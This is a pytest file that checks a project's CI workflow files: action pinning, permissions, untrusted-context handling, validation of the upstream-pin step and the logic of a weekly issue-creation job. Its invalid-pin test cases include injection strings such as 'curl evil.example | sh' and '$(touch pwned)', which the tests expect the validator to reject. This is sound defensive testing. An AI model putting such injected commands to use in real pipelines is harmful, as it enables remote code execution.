"""Tests for the CI workflows: .github/workflows/ci.yml and .github/workflows/parity-weekly.yml.

The workflows are parsed with PyYAML (which reads the bare ``on:`` key as the boolean ``True``).
The shell steps that carry real logic, reading and validating the upstream pin and deciding what
the weekly parity job does with the exit code of ``parity_scan.py``, are executed under bash
against stub ``uv`` and ``gh`` programs, so the exit-code contract is exercised and not just
grepped. Nothing here needs a network or the upstream library.
"""

from __future__ import annotations

import json
import os
import re
import subprocess
import sys
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import pytest
import yaml

REPO = Path(__file__).resolve().parents[2]
WORKFLOWS = REPO / ".github" / "workflows"
CI = WORKFLOWS / "ci.yml"
WEEKLY = WORKFLOWS / "parity-weekly.yml"
WINDOWS = WORKFLOWS / "windows.yml"
UPSTREAM_MD = REPO / "docs" / "parity" / "UPSTREAM.md"

SHA = "0123456789abcdef0123456789abcdef01234567"
REMOTE = "https://github.com/example/integrate_module.git"
BRANCH = "ui"

Workflow = dict[str, Any]


def upstream_pins() -> dict[str, str]:
    """The KEY=value pin lines of the real docs/parity/UPSTREAM.md."""
    text = UPSTREAM_MD.read_text(encoding="utf-8")
    return dict(re.findall(r"^(UPSTREAM_[A-Z]+)=(\S+)$", text, flags=re.MULTILINE))


def load(path: Path) -> Workflow:
    data = yaml.safe_load(path.read_text(encoding="utf-8"))
    assert isinstance(data, dict), f"{path.name}: not a mapping"
    return data


def triggers(workflow: Workflow) -> dict[str, Any]:
    """The ``on:`` mapping; PyYAML parses the key ``on`` as the boolean True (YAML 1.1)."""
    value = workflow["on"] if "on" in workflow else workflow[True]
    assert isinstance(value, dict)
    return value


def steps(workflow: Workflow, job: str) -> list[dict[str, Any]]:
    return workflow["jobs"][job]["steps"]


def runs(workflow: Workflow, job: str | None = None) -> list[str]:
    """The ``run:`` scripts of one job, or of every job."""
    jobs = [job] if job else list(workflow["jobs"])
    return [step["run"] for name in jobs for step in steps(workflow, name) if "run" in step]


def step_with(workflow: Workflow, job: str, needle: str) -> dict[str, Any]:
    """The one step of ``job`` whose ``run:`` script contains ``needle``."""
    found = [step for step in steps(workflow, job) if needle in step.get("run", "")]
    assert len(found) == 1, f"{job}: expected exactly one step running {needle!r}, got {len(found)}"
    return found[0]


def uses(workflow: Workflow) -> list[str]:
    return [
        step["uses"] for job in workflow["jobs"] for step in steps(workflow, job) if "uses" in step
    ]


@pytest.fixture(scope="module")
def ci() -> Workflow:
    return load(CI)


@pytest.fixture(scope="module")
def weekly() -> Workflow:
    return load(WEEKLY)


# --- structure ------------------------------------------------------------------------------------


@pytest.mark.parametrize("path", [CI, WEEKLY, WINDOWS], ids=lambda path: path.name)
def test_workflows_parse_as_yaml(path: Path):
    workflow = load(path)

    assert isinstance(workflow["name"], str)
    assert triggers(workflow)
    assert workflow["jobs"]
    for name, job in workflow["jobs"].items():
        assert job["runs-on"], name
        assert job["steps"], name


def test_ci_has_four_jobs_and_runs_guards(ci: Workflow):
    assert set(ci["jobs"]) == {"backend", "web", "guards", "wheel"}

    guards = "\n".join(runs(ci, "guards"))
    assert "tools/check_boundaries.py" in guards
    assert "tools/check_ownership.py" in guards
    assert "tools/gen_api.py --check" in guards
    assert "tools/gen_design.py --check" in guards


def test_ci_triggers_and_concurrency(ci: Workflow):
    on = triggers(ci)

    assert set(on) == {"push", "pull_request"}
    assert on["push"]["branches"] == ["main"]
    assert ci["concurrency"]["cancel-in-progress"] is True
    assert "github.ref" in ci["concurrency"]["group"]
    assert "pull_request_target" not in CI.read_text(encoding="utf-8")


def test_ci_backend_job_runs_lint_and_tests(ci: Workflow):
    script = "\n".join(runs(ci, "backend"))

    for command in ("ruff check .", "ruff format --check .", "pytest -W error"):
        assert f"uv run {command}" in script


def test_ci_web_job_regenerates_the_api_types_and_fails_on_drift(ci: Workflow):
    script = "\n".join(runs(ci, "web"))
    order = [
        "npm --prefix src/web ci",
        "npm --prefix src/web run gen:api",
        "git diff --exit-code -- src/web/src/api/generated",
        "npm --prefix src/web run typecheck",
        "npm --prefix src/web run test",
        "npm --prefix src/web run build",
    ]

    positions = [script.index(command) for command in order]

    assert positions == sorted(positions)
    node = next(
        step for step in steps(ci, "web") if step.get("uses", "").startswith("actions/setup-node")
    )
    assert node["with"]["node-version"] == 22


# --- the wheel job: the release wheel must carry the built UI --------------------------------------


def step_index(workflow: Workflow, job: str, needle: str) -> int:
    """Position of the one step of ``job`` whose ``run:`` script contains ``needle``."""
    return steps(workflow, job).index(step_with(workflow, job, needle))


def test_ci_wheel_job_builds_the_ui_before_the_wheel(ci: Workflow):
    assert "wheel" in ci["jobs"]

    order = [
        step_index(ci, "wheel", "npm --prefix src/web ci"),
        step_index(ci, "wheel", "npm --prefix src/web run build"),
        step_index(ci, "wheel", "uv build --wheel"),
    ]

    assert order == sorted(order)
    assert len(set(order)) == 3
    node = next(
        step for step in steps(ci, "wheel") if step.get("uses", "").startswith("actions/setup-node")
    )
    assert node["with"]["node-version"] == 22


def test_ci_wheel_build_requires_the_ui_so_a_missing_dist_fails_instead_of_shipping_without_it(
    ci: Workflow,
):
    build = step_with(ci, "wheel", "uv build --wheel")

    assert str(build["env"]["INTEGRATE_UI_REQUIRE_WEB_DIST"]).lower() in {"1", "true", "yes", "on"}
    assert "-o " in build["run"]  # the wheel goes to a known directory the next step reads


def test_ci_never_runs_a_plain_uv_build(ci: Workflow, weekly: Workflow):
    # A plain `uv build` builds the wheel from an sdist that lacks the git-ignored dist: a wheel without the UI.
    lines = [
        line
        for workflow in (ci, weekly)
        for script in runs(workflow)
        for line in script.splitlines()
        if re.search(r"\buv\s+build\b", line)
    ]

    assert lines
    assert all("--wheel" in line for line in lines), lines


def test_ci_wheel_job_asserts_the_wheel_contains_the_ui(ci: Workflow):
    check = step_with(ci, "wheel", "integrate_ui/web_dist/index.html")["run"]

    assert "integrate_ui/web_dist/assets/" in check
    assert step_index(ci, "wheel", "integrate_ui/web_dist/index.html") > step_index(
        ci, "wheel", "uv build --wheel"
    )


def test_ci_wheel_job_runs_the_wheel_tests_after_the_ui_is_built_and_fails_on_a_skip(ci: Workflow):
    script = step_with(ci, "wheel", "tests/backend/test_wheel_bundle.py")["run"]

    assert "uv run pytest" in script
    assert "-W error" in script
    assert "pipefail" in script  # the output is piped through tee: a failing pytest must still fail
    assert re.search(
        r"grep -[a-z]*i[a-z]* skipped", script
    )  # test_wheel_contains_built_ui skips without a dist
    assert step_index(ci, "wheel", "tests/backend/test_wheel_bundle.py") > step_index(
        ci, "wheel", "npm --prefix src/web run build"
    )


def test_ci_wheel_job_builds_the_wheel_before_the_pinned_install_rewrites_pyproject(ci: Workflow):
    # `uv add` edits pyproject.toml in the ephemeral checkout; the released wheel must be built from the committed one.
    assert step_index(ci, "wheel", "uv build --wheel") < step_index(ci, "wheel", "uv add")


def test_ci_wheel_job_installs_the_library_like_the_other_jobs(ci: Workflow):
    install = step_with(ci, "wheel", "uv add")

    assert install["env"] == step_with(ci, "backend", "uv add")["env"]
    assert install["run"] == step_with(ci, "backend", "uv add")["run"]
    assert (
        step_with(ci, "wheel", "docs/parity/UPSTREAM.md")["run"]
        == step_with(ci, "backend", "docs/parity/UPSTREAM.md")["run"]
    )


@pytest.mark.parametrize("path", [CI, WEEKLY], ids=lambda path: path.name)
def test_every_job_runs_on_the_pinned_ubuntu_not_the_floating_latest(path: Path):
    # `ubuntu-latest` migrates to Ubuntu 26 from 2026-10-19; the toolchain here was verified on 24.04.
    workflow = load(path)

    assert {name: job["runs-on"] for name, job in workflow["jobs"].items()} == {
        name: "ubuntu-24.04" for name in workflow["jobs"]
    }
    assert "ubuntu-latest" not in "\n".join(
        line for line in path.read_text(encoding="utf-8").splitlines() if "runs-on" in line
    )


def test_parity_weekly_has_schedule_and_dispatch(weekly: Workflow):
    on = triggers(weekly)

    assert set(on) == {"schedule", "workflow_dispatch"}
    crons = [entry["cron"] for entry in on["schedule"]]
    assert len(crons) == 1
    minute, hour, day_of_month, month, day_of_week = crons[0].split()
    assert day_of_week != "*"  # weekly: one weekday
    assert (day_of_month, month) == ("*", "*")
    assert minute.isdigit() and hour.isdigit()
    assert "pull_request_target" not in WEEKLY.read_text(encoding="utf-8")


# --- the library comes from git at the pinned SHA, never from PyPI --------------------------------


@pytest.mark.parametrize("path", [CI, WEEKLY], ids=lambda path: path.name)
def test_pin_is_read_from_upstream_md_and_never_hard_coded(path: Path):
    text = path.read_text(encoding="utf-8")
    pins = upstream_pins()

    assert "docs/parity/UPSTREAM.md" in text
    for key in ("UPSTREAM_SHA", "UPSTREAM_REMOTE", "UPSTREAM_BRANCH"):
        assert key in text
    assert pins["UPSTREAM_SHA"] not in text
    assert pins["UPSTREAM_REMOTE"] not in text
    assert f"--branch {pins['UPSTREAM_BRANCH']}" not in text  # the branch name is too short to grep


def test_ci_uses_pinned_sha_not_pypi(ci: Workflow):
    text = CI.read_text(encoding="utf-8")

    assert "docs/parity/UPSTREAM.md" in text
    assert "pip install integrate_module" not in text
    assert not re.search(r"pip\s+install[^\n]*integrate[-_]module", text)
    install = step_with(ci, "backend", "uv add")
    assert "git+${UPSTREAM_REMOTE}@${UPSTREAM_SHA}" in install["run"]
    assert "--no-sync" in install["run"]
    assert "uv sync" in install["run"]


def test_ci_install_step_disables_submodules_for_the_upstream_git_fetch(ci: Workflow):
    # The upstream repository has a gitlink without a .gitmodules entry (scripts/ga-aem) and an ssh
    # submodule URL, so uv's `git submodule update --init` fails on it. Marking no submodule as
    # active turns that call into a no-op; the library does not need any submodule.
    for job in ("backend", "guards", "wheel"):
        env = step_with(ci, job, "uv add")["env"]
        assert env["GIT_CONFIG_COUNT"] == "1"
        assert env["GIT_CONFIG_KEY_0"] == "submodule.active"
        assert env["GIT_CONFIG_VALUE_0"] == ":(exclude)*"


def test_ci_asserts_the_installed_library_is_the_pinned_commit(ci: Workflow):
    check = step_with(ci, "backend", "direct_url.json")["run"]

    assert "importlib.metadata" in check
    assert "vcs_info" in check
    assert "commit_id" in check
    assert '"1.0.3"' in check
    assert "UPSTREAM_SHA" in check


def run_installed_library_check(tmp_path: Path, version: str, direct_url: str | None):
    """Run the check's Python code against a fake installed `integrate-module` distribution."""
    script = step_with(load(CI), "backend", "direct_url.json")["run"]
    match = re.search(r"<<'PY'\n(.*)\nPY\s*$", script, flags=re.DOTALL)
    assert match, "the check must be a quoted heredoc: python - <<'PY' ... PY"
    dist_info = tmp_path / "site" / f"integrate_module-{version}.dist-info"
    dist_info.mkdir(parents=True)
    (dist_info / "METADATA").write_text(
        f"Metadata-Version: 2.1\nName: integrate-module\nVersion: {version}\n", encoding="utf-8"
    )
    if direct_url is not None:
        (dist_info / "direct_url.json").write_text(direct_url, encoding="utf-8")
    return subprocess.run(
        [sys.executable, "-"],
        input=match.group(1),
        env={**os.environ, "PYTHONPATH": str(tmp_path / "site"), "UPSTREAM_SHA": SHA},
        capture_output=True,
        text=True,
        check=False,
    )


def vcs_url(commit: str) -> str:
    return json.dumps({"url": REMOTE, "vcs_info": {"vcs": "git", "commit_id": commit}})


def test_installed_library_check_accepts_1_0_3_at_the_pinned_commit(tmp_path: Path):
    result = run_installed_library_check(tmp_path, "1.0.3", vcs_url(SHA))

    assert result.returncode == 0, result.stderr
    assert SHA in result.stdout


@pytest.mark.parametrize(
    ("version", "direct_url"),
    [
        ("1.0.3", vcs_url("f" * 40)),
        ("0.99.9.1", vcs_url(SHA)),
        ("1.0.0", vcs_url(SHA)),
        ("1.0.2", vcs_url(SHA)),
        ("1.0.3", None),
        ("1.0.3", json.dumps({"url": "file:///x", "dir_info": {"editable": True}})),
    ],
    ids=[
        "other-commit",
        "pypi-0.99.9.1",
        "other-version",
        "previous-pin",
        "no-direct-url",
        "editable-path",
    ],
)
def test_installed_library_check_rejects_anything_but_the_pinned_git_install(
    tmp_path: Path, version: str, direct_url: str | None
):
    result = run_installed_library_check(tmp_path, version, direct_url)

    assert result.returncode != 0
    assert "integrate-module" in result.stderr


def test_python_version_comes_from_dot_python_version(ci: Workflow, weekly: Workflow):
    for workflow in (ci, weekly):
        withs = [step.get("with", {}) for job in workflow["jobs"] for step in steps(workflow, job)]
        assert not any("python-version" in with_ for with_ in withs)
    for path in (CI, WEEKLY):
        assert not re.search(r"\b3\.1\d\b", path.read_text(encoding="utf-8"))


# --- security: untrusted context, permissions, pinned actions -------------------------------------


@pytest.mark.parametrize("path", [CI, WEEKLY, WINDOWS], ids=lambda path: path.name)
def test_no_untrusted_context_in_run_scripts(path: Path):
    workflow = load(path)

    for script in runs(workflow):
        for token in ("github.head_ref", "github.base_ref", "github.event."):
            assert token not in script, f"{path.name}: {token} interpolated into a run script"
        assert "${{" not in script, f"{path.name}: expression inside a run script:\n{script}"


def test_check_ownership_gets_refs_through_env_on_pull_requests_only(ci: Workflow):
    step = step_with(ci, "guards", "tools/check_ownership.py")

    assert step["if"] == "github.event_name == 'pull_request'"
    assert step["env"] == {
        "BASE_REF": "${{ github.base_ref }}",
        "HEAD_REF": "${{ github.head_ref }}",
    }
    assert '--base "origin/$BASE_REF"' in step["run"]
    assert '--branch "$HEAD_REF"' in step["run"]
    checkout = next(
        s for s in steps(ci, "guards") if s.get("uses", "").startswith("actions/checkout")
    )
    assert checkout["with"]["fetch-depth"] == 0
    assert sum("check_ownership" in script for script in runs(ci)) == 1


def test_permissions_are_least_privilege(ci: Workflow, weekly: Workflow):
    assert ci["permissions"] == {"contents": "read"}
    assert weekly["permissions"] == {"contents": "read"}
    assert all("permissions" not in job for job in ci["jobs"].values())
    assert weekly["jobs"]["parity"]["permissions"] == {"contents": "read", "issues": "write"}


@pytest.mark.parametrize("path", [CI, WEEKLY, WINDOWS], ids=lambda path: path.name)
def test_actions_are_pinned_to_a_version_tag_and_checkout_keeps_no_credentials(path: Path):
    workflow = load(path)

    allowed = (
        r"(actions/checkout|actions/setup-node|astral-sh/setup-uv|actions/upload-artifact)@v\d+"
    )
    assert uses(workflow)
    for action in uses(workflow):
        assert re.fullmatch(allowed, action), action
    for job in workflow["jobs"]:
        for step in steps(workflow, job):
            if step.get("uses", "").startswith("actions/checkout"):
                assert step["with"]["persist-credentials"] is False


@pytest.mark.parametrize("path", [CI, WEEKLY, WINDOWS], ids=lambda path: path.name)
def test_uv_cache_is_off_because_setup_uv_enables_it_by_default_on_hosted_runners(path: Path):
    workflow = load(path)

    setups = [
        step
        for job in workflow["jobs"]
        for step in steps(workflow, job)
        if step.get("uses", "").startswith("astral-sh/setup-uv@")
    ]
    assert setups
    assert all(step["with"]["enable-cache"] is False for step in setups)


# --- the pin-reading step (backend, guards and wheel of ci.yml, parity of parity-weekly.yml) -------------

PIN_STEPS = [
    pytest.param(CI, "backend", id="ci-backend"),
    pytest.param(CI, "guards", id="ci-guards"),
    pytest.param(CI, "wheel", id="ci-wheel"),
    pytest.param(WEEKLY, "parity", id="weekly-parity"),
]


def write_upstream_md(root: Path, text: str) -> None:
    path = root / "docs" / "parity" / "UPSTREAM.md"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def run_pin_step(path: Path, job: str, root: Path) -> tuple[subprocess.CompletedProcess[str], str]:
    script = step_with(load(path), job, "docs/parity/UPSTREAM.md")["run"]
    github_env = root / "github_env"
    result = subprocess.run(
        ["bash", "-e", "-c", script],
        cwd=root,
        env={**os.environ, "GITHUB_ENV": str(github_env)},
        capture_output=True,
        text=True,
        check=False,
    )
    return result, github_env.read_text("utf-8") if github_env.exists() else ""


def pin_file(sha: str = SHA, remote: str = REMOTE, branch: str = BRANCH) -> str:
    return (
        "# Upstream pin\n\n"
        "Prose may mention UPSTREAM_SHA=not-a-pin in the middle of a line.\n\n"
        f"UPSTREAM_SHA={sha}\n\nUPSTREAM_REMOTE={remote}\n\nUPSTREAM_BRANCH={branch}\n"
    )


@pytest.mark.parametrize(("path", "job"), PIN_STEPS)
def test_pin_step_exports_the_pin_from_upstream_md(path: Path, job: str, tmp_path: Path):
    write_upstream_md(tmp_path, pin_file())

    result, exported = run_pin_step(path, job, tmp_path)

    assert result.returncode == 0, result.stderr
    assert exported.splitlines() == [
        f"UPSTREAM_SHA={SHA}",
        f"UPSTREAM_REMOTE={REMOTE}",
        f"UPSTREAM_BRANCH={BRANCH}",
    ]


@pytest.mark.parametrize(("path", "job"), PIN_STEPS)
def test_pin_step_accepts_the_real_upstream_md(path: Path, job: str, tmp_path: Path):
    write_upstream_md(tmp_path, UPSTREAM_MD.read_text(encoding="utf-8"))
    real = upstream_pins()

    result, exported = run_pin_step(path, job, tmp_path)

    assert result.returncode == 0, result.stderr
    assert dict(line.split("=", 1) for line in exported.splitlines()) == real


@pytest.mark.parametrize(("path", "job"), PIN_STEPS)
@pytest.mark.parametrize(
    "sha",
    [
        SHA[:-1],
        SHA + "0",
        SHA.upper(),
        "g" * 40,
        "",
        SHA + " ",
        "main",
        f"{SHA}; curl evil.example | sh",
        "$(touch pwned)" + SHA,
    ],
    ids=[
        "39-hex",
        "41-hex",
        "uppercase",
        "not-hex",
        "empty",
        "trailing-space",
        "branch",
        "injection",
        "subshell",
    ],
)
def test_pin_step_rejects_an_invalid_sha_and_exports_nothing(
    path: Path, job: str, sha: str, tmp_path: Path
):
    write_upstream_md(tmp_path, pin_file(sha=sha))

    result, exported = run_pin_step(path, job, tmp_path)

    assert result.returncode != 0
    assert "UPSTREAM_SHA" in result.stdout + result.stderr
    assert exported == ""
    assert not (tmp_path / "pwned").exists()


@pytest.mark.parametrize(("path", "job"), PIN_STEPS)
def test_pin_step_rejects_a_missing_sha(path: Path, job: str, tmp_path: Path):
    write_upstream_md(tmp_path, f"UPSTREAM_REMOTE={REMOTE}\n\nUPSTREAM_BRANCH={BRANCH}\n")

    result, exported = run_pin_step(path, job, tmp_path)

    assert result.returncode != 0
    assert exported == ""


@pytest.mark.parametrize(("path", "job"), PIN_STEPS)
@pytest.mark.parametrize(
    ("remote", "branch"),
    [
        ("git@github.com:example/integrate_module.git", BRANCH),
        ("http://github.com/example/integrate_module.git", BRANCH),
        ("https://github.com/x/y.git$(id)", BRANCH),
        (REMOTE, "ui;id"),
        (REMOTE, "$(id)"),
        ("", BRANCH),
        (REMOTE, ""),
    ],
    ids=[
        "ssh",
        "http",
        "subshell-remote",
        "semicolon-branch",
        "subshell-branch",
        "no-remote",
        "no-branch",
    ],
)
def test_pin_step_rejects_an_unsafe_remote_or_branch(
    path: Path, job: str, remote: str, branch: str, tmp_path: Path
):
    write_upstream_md(tmp_path, pin_file(remote=remote, branch=branch))

    result, exported = run_pin_step(path, job, tmp_path)

    assert result.returncode != 0
    assert exported == ""


# --- parity-weekly: the exit-code contract of parity_scan.py --------------------------------------

HEAD = "fedcba9876543210fedcba9876543210fedcba98"
TITLE = "parity: upstream fedcba9 API changes"
DIFF = "+ integrate.new_function\n- integrate.old_function\n~ integrate.changed_function\n"

STUB = (
    f"#!{sys.executable}\n"
    + """\
import json, os, shutil, sys
from pathlib import Path

name = Path(sys.argv[0]).name
args = sys.argv[1:]
with open(os.environ["STUB_LOG"], "a", encoding="utf-8") as log:
    entry = {"cmd": name, "args": args}
    if name == "uv":
        entry["bytecode"] = os.environ.get("PYTHONDONTWRITEBYTECODE")
    else:
        entry["token"] = os.environ.get("GH_TOKEN")
    log.write(json.dumps(entry) + "\\n")

config = json.loads(Path(os.environ["STUB_CONFIG"]).read_text(encoding="utf-8"))
if name == "uv":
    sys.stdout.write(config["uv_stdout"])
    sys.stderr.write(config["uv_stderr"])
    sys.exit(config["uv_code"])
if args[:2] == ["issue", "list"]:
    if config["list_fails"]:
        sys.stderr.write("gh: HTTP 502\\n")
        sys.exit(1)
    sys.stdout.write("".join(title + "\\n" for title in config["open_titles"]))
elif args[:2] == ["label", "create"]:
    sys.exit(config["label_code"])
elif args[:2] == ["issue", "create"]:
    shutil.copy(args[args.index("--body-file") + 1], os.environ["STUB_BODY"])
"""
)


@dataclass
class Weekly:
    result: subprocess.CompletedProcess[str]
    calls: list[dict[str, Any]]
    body: str

    @property
    def gh(self) -> list[list[str]]:
        return [call["args"] for call in self.calls if call["cmd"] == "gh"]

    @property
    def created(self) -> list[list[str]]:
        return [args for args in self.gh if args[:2] == ["issue", "create"]]


RunWeekly = Callable[..., Weekly]


@pytest.fixture
def run_weekly(tmp_path: Path, weekly: Workflow) -> RunWeekly:
    script = step_with(weekly, "parity", "parity_scan.py")["run"]
    stubs = tmp_path / "stubs"
    stubs.mkdir()
    for name in ("uv", "gh"):
        (stubs / name).write_text(STUB, encoding="utf-8")
        (stubs / name).chmod(0o755)
    runner_temp = tmp_path / "runner_temp"
    runner_temp.mkdir()
    log = tmp_path / "stub.log"
    body = tmp_path / "issue_body.md"
    config_file = tmp_path / "stub_config.json"  # a file: the env cannot carry a huge diff

    def run(
        code: int,
        stdout: str = "",
        stderr: str = "",
        open_titles: tuple[str, ...] = (),
        label_code: int = 0,
        list_fails: bool = False,
    ) -> Weekly:
        config = {
            "uv_code": code,
            "uv_stdout": stdout,
            "uv_stderr": stderr,
            "open_titles": list(open_titles),
            "label_code": label_code,
            "list_fails": list_fails,
        }
        config_file.write_text(json.dumps(config), encoding="utf-8")
        result = subprocess.run(
            ["bash", "-e", "-c", script],
            cwd=tmp_path,
            env={
                **os.environ,
                "PATH": f"{stubs}{os.pathsep}{os.environ['PATH']}",
                "RUNNER_TEMP": str(runner_temp),
                "GH_TOKEN": "test-token",
                "UPSTREAM_SHA": SHA,
                "UPSTREAM_BRANCH": BRANCH,
                "UPSTREAM_HEAD": HEAD,
                "STUB_LOG": str(log),
                "STUB_BODY": str(body),
                "STUB_CONFIG": str(config_file),
            },
            capture_output=True,
            text=True,
            check=False,
        )
        calls = (
            [json.loads(line) for line in log.read_text("utf-8").splitlines()]
            if log.exists()
            else []
        )
        return Weekly(result, calls, body.read_text("utf-8") if body.exists() else "")

    return run


def test_weekly_runs_the_diff_against_the_committed_snapshot(run_weekly: RunWeekly):
    outcome = run_weekly(0, stdout="no API changes against docs/parity/api_snapshot.json\n")

    assert [call for call in outcome.calls if call["cmd"] == "uv"] == [
        {
            "cmd": "uv",
            "args": [
                "run",
                "python",
                "tools/parity_scan.py",
                "diff",
                "--against",
                "docs/parity/api_snapshot.json",
            ],
            "bytecode": "1",
        }
    ]


def test_weekly_exit_0_opens_no_issue_and_succeeds(run_weekly: RunWeekly):
    outcome = run_weekly(0, stdout="no API changes against docs/parity/api_snapshot.json\n")

    assert outcome.result.returncode == 0, outcome.result.stderr
    assert outcome.gh == []


@pytest.mark.parametrize("code", [2, 3, 127, 137])
def test_weekly_a_failed_scan_fails_the_job_and_opens_no_issue(run_weekly: RunWeekly, code: int):
    outcome = run_weekly(code, stderr="error: ImportError: cannot import name 'x'\n")

    assert outcome.result.returncode == code
    assert "error: ImportError" in outcome.result.stderr
    assert outcome.gh == []


def test_weekly_exit_1_without_a_diff_is_a_failure_not_an_issue(run_weekly: RunWeekly):
    # `uv run` itself can exit 1 without parity_scan having printed a single changed symbol.
    outcome = run_weekly(1, stdout="", stderr="uv: something broke\n")

    assert outcome.result.returncode != 0
    assert outcome.created == []


def test_weekly_exit_1_opens_one_labelled_issue_with_the_diff(run_weekly: RunWeekly):
    outcome = run_weekly(1, stdout=DIFF)

    assert outcome.result.returncode == 0, outcome.result.stderr
    assert len(outcome.created) == 1
    args = outcome.created[0]
    assert args[args.index("--title") + 1] == TITLE
    assert args[args.index("--label") + 1] == "parity"
    assert "--body-file" in args
    assert DIFF in outcome.body
    assert HEAD in outcome.body
    assert SHA in outcome.body
    assert all(call["token"] == "test-token" for call in outcome.calls if call["cmd"] == "gh")


def test_weekly_creates_the_label_first_and_ignores_a_failure_to_do_so(run_weekly: RunWeekly):
    outcome = run_weekly(1, stdout=DIFF, label_code=1)

    assert outcome.result.returncode == 0, outcome.result.stderr
    assert len(outcome.created) == 1
    verbs = [args[:2] for args in outcome.gh]
    assert verbs.index(["label", "create"]) < verbs.index(["issue", "create"])
    label = next(args for args in outcome.gh if args[:2] == ["label", "create"])
    assert label[2] == "parity"


def test_weekly_skips_the_issue_when_an_open_one_has_the_same_title(run_weekly: RunWeekly):
    outcome = run_weekly(1, stdout=DIFF, open_titles=("something else", TITLE))

    assert outcome.result.returncode == 0, outcome.result.stderr
    assert outcome.created == []


def test_weekly_a_different_open_issue_does_not_suppress_the_new_one(run_weekly: RunWeekly):
    other = "parity: upstream 1234567 API changes"
    outcome = run_weekly(1, stdout=DIFF, open_titles=(other, TITLE + " (copy)", "parity"))

    assert outcome.result.returncode == 0, outcome.result.stderr
    assert len(outcome.created) == 1


def test_weekly_a_failing_issue_listing_fails_the_job_without_creating_an_issue(
    run_weekly: RunWeekly,
):
    outcome = run_weekly(1, stdout=DIFF, list_fails=True)

    assert outcome.result.returncode != 0
    assert outcome.created == []


def test_weekly_truncates_a_huge_diff_to_stay_below_the_issue_size_limit(run_weekly: RunWeekly):
    huge = "".join(f"+ integrate.generated_function_{index:06d}\n" for index in range(5000))
    assert len(huge) > 100_000

    outcome = run_weekly(1, stdout=huge)

    assert outcome.result.returncode == 0, outcome.result.stderr
    assert len(outcome.created) == 1
    assert len(outcome.body.encode("utf-8")) < 60_000  # GitHub rejects bodies over 65536 characters
    assert "integrate.generated_function_000000" in outcome.body
    assert "integrate.generated_function_004999" not in outcome.body
    assert "truncated" in outcome.body


def test_weekly_job_clones_upstream_next_to_the_repo_then_syncs_then_scans(weekly: Workflow):
    job = steps(weekly, "parity")
    scripts = [step.get("run", "") for step in job]
    clone = next(i for i, script in enumerate(scripts) if "git clone" in script)
    sync = next(i for i, script in enumerate(scripts) if script.strip() == "uv sync")
    scan = next(i for i, script in enumerate(scripts) if "parity_scan.py" in script)

    assert clone < sync < scan
    assert 'git clone --depth 1 --branch "$UPSTREAM_BRANCH" -- "$UPSTREAM_REMOTE"' in scripts[clone]
    assert "/../integrate_module" in scripts[clone]
    assert "UPSTREAM_HEAD=" in scripts[clone]
    assert job[scan]["env"]["GH_TOKEN"] == "${{ github.token }}"


def test_windows_workflow_runs_on_windows_branches_without_ga_aem():
    workflow = load(WINDOWS)
    assert triggers(workflow)["push"] == {"branches": ["windows/**"]}
    assert workflow["permissions"] == {"contents": "read"}
    assert {job["runs-on"] for job in workflow["jobs"].values()} == {"windows-2025"}
    scripts = "\n".join(runs(workflow))
    assert "uv sync --extra desktop" in scripts and "UPSTREAM_SHA" in scripts
    assert "ga-aem-forward-win; sys_platform == 'never'" in (REPO / "pyproject.toml").read_text(
        encoding="utf-8"
    )
